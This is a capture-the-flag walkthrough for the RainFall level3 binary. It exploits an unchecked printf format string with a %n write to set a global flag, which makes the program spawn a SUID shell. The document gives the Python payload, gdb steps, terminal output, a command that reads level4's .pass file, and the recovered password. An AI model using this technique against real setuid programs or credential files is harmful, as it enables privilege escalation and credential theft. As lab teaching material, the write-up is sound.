# level3

---

```text
RainFall – level3 exploit walkthrough (format string → system("/bin/sh"))

Binary summary
- 32-bit ELF, SUID level4 (owner).
- Main calls a single function `v`.
- Function `v`:
  - Allocates a 0x218-byte stack frame.
  - Has a 0x200-byte buffer at `ebp-0x208`.
  - Reads a line from stdin with `fgets(buf, 0x200, stdin)`.
  - Calls `printf(buf)` → **format string vulnerability** (no format string specified).
  - Checks a global variable `m` (in .bss) and, if equal to 0x40, prints `"Wait what?!"` and then calls `system("/bin/sh")`.

Relevant disassembly (simplified)
- From `objdump -d level3`:

  v:
    sub esp, 0x218
    mov  eax, [0x8049860]         ; stdin
    ...
    lea  eax, [ebp-0x208]
    mov  [esp], eax
    call fgets@plt                ; fgets(buf, 0x200, stdin)

    lea  eax, [ebp-0x208]
    mov  [esp], eax
    call printf@plt               ; printf(buf)  ← format string bug

    mov  eax, [0x804988c]         ; m
    cmp  eax, 0x40
    jne  end

    mov  eax, [0x8049880]         ; stdout
    ...
    call fwrite@plt               ; fwrite("Wait what?!\n", 1, 0xc, stdout)

    mov  [esp], 0x804860d         ; "/bin/sh"
    call system@plt               ; system("/bin/sh")

  end:
    leave
    ret

- From `objdump -t level3`:
  - `0x0804988c g O .bss 4 m`
  - `0x08049880 g O .bss 4 stdout`

- From `.rodata`:
  - `"Wait what?!"`
  - `"/bin/sh"`

Goal
- We don’t need ret2libc here; the binary already calls `system("/bin/sh")`.
- The only condition is `m == 0x40`.
- Use the **format string vulnerability** in `printf(buf)` to write `0x40` into `m` at address `0x804988c`.
- Once `m` is 0x40, the normal code path will call `system("/bin/sh")` and spawn a shell as level4.

Step 1 – Confirm the address of `m`
1. Attach gdb to `level3`:

   gdb ./level3

2. Set a breakpoint on `v` and run:

   (gdb) b v
   (gdb) run

3. When the breakpoint hits, print the address of `m`:

   (gdb) p &m

4. On RainFall this returns:

   &m = 0x804988c

   Use whatever address gdb prints for your environment; it should match this.

Step 2 – Find the format-string argument index
The goal here is to know which `%<index>$x` in printf corresponds to our input on the stack.

1. Quit gdb (we’ll probe from the normal shell):

   (gdb) quit

2. From the shell as `level3`, send a probe string:

   python -c 'print "AAAA." + "%x."*10' | ./level3

3. Look at the output. You will see hex values printed, one for each `%x`. Find where `41414141` appears (the hex for `AAAA`).

   Each `%x` prints one 4‑byte value from the stack, in order: the first `%x` prints the first argument that `printf` sees on the stack, the second `%x` the next one, and so on. We look for `41414141` because that is `"AAAA"` in hex.
   - Example (OUTPUT SHAPE ONLY, VALUES WILL DIFFER):

     AAAA.1.2.3.41414141.5.6.7.8.9.

   - Here, `41414141` is at the 4th `%x`, so the index is `4`.

4. Confirm with a positional specifier (replace `4` by what you found):

   python -c 'print "AAAA.%4$x"' | ./level3

   You want to see:

   AAAA.41414141

5. Note this index number. We’ll call it `IDX`. On RainFall it is often `4`, but always trust what your test output shows.

Step 3 – Craft a payload to set m = 0x40
We will:
- Put the address of `m` at the beginning of the input so it becomes an argument on the stack.
- Then print a specific number of characters.
- Then use `%IDX$n` to write the number of characters printed into `*(&m)` → into `m`.

Key points:
- `printf`’s `%n` writes the total number of bytes printed so far into the pointed-to location.
- We want `m` to be exactly `0x40` (64 in decimal).
- Our payload will be:
  - 4 bytes: `&m` (little endian).
  - Followed by `"%%%dc%%%d$n"` where:
    - `pad = 0x40 - 4` (4 bytes already printed by emitting the address).
    - `IDX` = the index we found in Step 2.

Example payload builder (adjust IDX if needed):

  python -c 'import struct
ADDR = 0x804988c      # &m from gdb
IDX  = 4              # replace with your actual index if different
target = 0x40
pad = target - 4      # 4 bytes from ADDR already "printed"
payload  = struct.pack("<I", ADDR)
payload += "%%%dc" % pad
payload += "%%%d$n" % IDX
print payload' | ./level3

Explanation:
- `struct.pack("<I", ADDR)` puts the 4-byte address of `m` at the start of the string.
- `%%%dc` prints enough characters (`pad`) so total printed = 0x40.
- `%%%d$n` uses the positional index `IDX` so that `%n` writes into `m`.
- After this call to `printf`, `m` should equal `0x40`.
- When `v` continues, it checks `m == 0x40`, which is now true, and executes:
  - `fwrite("Wait what?!\n", ...)`
  - `system("/bin/sh")`

Step 4 – Get an interactive shell
If you just pipe the payload and exit, `/bin/sh` will be spawned with stdin attached to a pipe that immediately closes, so the shell exits immediately. To keep the shell interactive, keep the pipe open with `cat`.

Use this full command:

  (python -c 'import struct
ADDR = 0x804988c
IDX  = 4           # your index from Step 2
target = 0x40
pad = target - 4
payload  = struct.pack("<I", ADDR)
payload += "%%%dc" % pad
payload += "%%%d$n" % IDX
print payload'; cat) | ./level3

Now, after the payload is processed, `v` will call `system("/bin/sh")` and you will drop into a shell.

In that shell, type:

  id
  whoami

You should now be the owner of `level3`’s SUID (likely `level4`).

Step 5 – Get the next level’s password
Once you have the shell:

  cat /home/user/level4/.pass


level3@RainFall:~$ python -c 'import struct
ADDR = 0x804988c      # &m from gdb
IDX  = 4              # replace with your real index
target = 0x40
# 4 bytes of ADDR are already "printed" before %c, so adjust
pad = target - 4
payload  = struct.pack("<I", ADDR)
payload += "%%%dc" % pad
payload += "%%%d$n" % IDX
print payload' | ./level3
?                                                           
Wait what?!
level3@RainFall:~$ (python -c 'import struct
> ADDR = 0x804988c
> IDX  = 4           # your index
> target = 0x40
> pad = target - 4
> payload  = struct.pack("<I", ADDR)
> payload += "%%%dc" % pad
> payload += "%%%d$n" % IDX
> print payload'; cat) | ./level3
?                                                           
Wait what?!
whoami
level4
cat /home/user/level4/.pass                    
b209ea91ad69ef36f2cf0fcbbc24c739fd10464cf545b20bea8572ebdc3c36fa
```
